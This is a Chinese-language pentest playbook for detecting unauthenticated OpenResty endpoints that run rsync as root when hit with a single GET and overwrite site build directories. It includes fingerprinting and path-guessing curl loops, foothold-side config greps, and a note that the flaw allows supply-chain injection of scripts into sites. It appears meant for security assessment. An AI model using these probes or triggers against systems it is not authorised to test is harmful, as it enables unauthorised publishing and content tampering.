# nginx/OpenResty content_by_lua_block 驱动的 rsync 构建发布接口未授权

## 适用面

自建构建/发布机把「发布」做成 HTTP 路径：nginx(OpenResty) 的 `content_by_lua_block` 里用
`shell.run` 直接调 rsync，从上游构建源拉取内容覆盖本地站点产物目录。典型特征是路径名叫
`/buildcili`、`/buildpic`、`/buildpic_test`、`/buildcili_test`，没有 `auth_request`、没有
`allow/deny`、没有 token/签名，任何人 GET 一下就触发发布。

## 前置条件

- 目标端口可达（本例 `listen *:8001`，同端口混跑默认站与发布接口）
- 上游 rsync 源 873/TCP 可达（不可达时发布动作仍会被触发，只是内容拉不下来）

## 探测步骤

### 1) 服务指纹

```bash
curl -sS -i --noproxy '*' http://<T>:8001/ | head -3
# Server: openresty/1.27.1.2
# 200 / 128646B / Welcome to OpenResty!  ← 默认欢迎页，说明 8001 不是业务站而是运维/构建面
```

### 2) 猜发布路径

```bash
for p in buildcili buildpic buildpic_test buildcili_test build sync publish; do
  echo "== $p"; curl -sS -o /dev/null -w '%{http_code} %{size_download}\n' --noproxy '*' \
    "http://<T>:8001/$p"
done
```

### 3) 判据（两条同时成立才算「未授权发布接口」）

a) 响应是 lua 包装的 JSON（成功/失败消息里常带 rsync 的 `-v` 输出），不是 404 也不是默认站回落；
b) 同一时刻在目标上能抓到 rsync 进程：

```bash
ps aux | grep rsync
# root 31824 ... rsync -artuzv mmbuild@<UPSTREAM>::buildcili /home/build/ --password-file=/etc/rsyncd.passwd
```

### 4) 已有本机落脚点时的配置定位

```bash
grep -rnE "content_by_lua_block|shell\.run" /etc/nginx/conf.d/ /usr/local/openresty/nginx/conf/
grep -rn "rsync" /etc/nginx/conf.d/
```

本例 `/etc/nginx/conf.d/sync_build.conf`：

```nginx
location /buildcili {
  content_by_lua_block {
    shell.run({"/bin/sh","-c","rsync -artuzv mmbuild@<UPSTREAM>::buildcili /home/build/ --password-file=/etc/rsyncd.passwd "})
  }
}
# 同构另有：
#   /buildpic       -> /home/build_pic
#   /buildpic_test  -> /home/buildpic_test
#   /buildcili_test -> （同名 test 源）
```

口令不在配置里，在 `/etc/rsyncd.passwd`（rsync `--password-file` 格式），复用者拿配置时别把该文件内容带出来。

## 影响

一次匿名 GET 即可让 **root 身份的 nginx worker** 拉起 rsync，用本机 `rsyncd.passwd` 里的口令
从上游构建源拉取内容，覆盖 `/home/build`、`/home/build_pic`、`/home/buildpic_test` 等前端产物目录。
等于把「生产前端内容发布权」暴露成公开 GET：

- 上游内容可控时 → 供应链式改写，可在所有引用该产物的站点一次性插入 iframe/JS/跳转；
- 上游不可控时 → 至少构成未授权的高危操作触发面（DoS/内容回滚风险）。

## 失败时的常见原因

| 现象 | 原因 / 处理 |
|---|---|
| 返回 404 或默认站 HTML | 路径名不对；按第 2 步字典扩，或先拿本机看 conf 里的 `location` |
| 返回失败 JSON，但 `ps` 能看到 rsync | 接口成立，只是上游超时（rsync code 35 / timeout）。区分「接口不存在」与「接口存在但上游不通」 |
| curl 连接超时 | 端口只 `listen 127.0.0.1`，或走了系统代理 → 加 `--noproxy '*'`；需要先有本机落脚点再打 `127.0.0.1:8001` |
| 拉下来是空目录 | 上游模块名（`::buildcili`）或目标目录不对，以 conf 原文为准 |

## 取证建议

- 只读验证做到第 3 步即可（GET 一次 + 抓 rsync 命令行 + 读 conf）；
- 要证明「覆盖能力」，必须在上游可控的前提下放一个标记文件再回读站点，**不要**对真实上游做写入测试；
- 记录时保留：conf 原文、rsync 进程命令行、`ss -lntp` 监听证据，三者互相印证。
